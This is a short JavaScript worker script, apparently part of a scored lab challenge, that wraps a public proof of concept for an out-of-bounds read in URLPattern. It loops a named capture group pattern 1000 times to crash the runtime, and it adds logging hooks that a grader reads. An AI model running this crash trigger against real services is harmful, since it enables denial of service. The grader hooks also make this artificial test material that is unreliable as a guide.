// URLPattern OOB test - Run 1000 times to trigger segfault


// ==== lab 附加（与公开 PoC 的唯一差异；PoC 逻辑本身原样）====
// [access] 行供容器内 supervisor 做崩溃归因（有 start 无 done = 崩溃时在途）；
// [award] 行是节点证据成立的持久记录（判分器读 workerd 日志）。
let __seq = 0;
function __access(ev, extra = "") {
  console.log(`[access] id=poc-urlstd#${ev === "start" ? ++__seq : __seq} ev=${ev}${extra ? " " + extra : ""}`);
}
function __award(node, flag) {
  if (flag) console.log(`[award] node=${node} flag=${flag}`);
}
export default {
  async fetch(request) {
    if (new URL(request.url).pathname === "/health") {
      return new Response(JSON.stringify({ service: "poc-urlstd", status: "alive" }), { headers: { "Content-Type": "application/json" } });
    }
    __access("start");
    try {
    const ITERATIONS = 1000;
    
    console.log(`[*] Running OOB pattern ${ITERATIONS} times...`);
    
    for (let i = 0; i < ITERATIONS; i++) {
      // Named capture group inside unnamed group - triggers OOB
      const p = new URLPattern({ pathname: "/((?<foo>x))" });
      const r = p.exec({ pathname: "/x" });
      
      // Access the groups to trigger the OOB read
      const groups = r?.pathname?.groups;
      const keys = Object.keys(groups || {});
      
      if (i % 100 === 0) {
        console.log(`[*] Iteration ${i}: keys = ${JSON.stringify(keys)}`);
      }
    }
    
    console.log(`[*] Done - no segfault`);
    
    return new Response("Done - no segfault\n");
    } finally {
      __access("done");
    }
  }
};
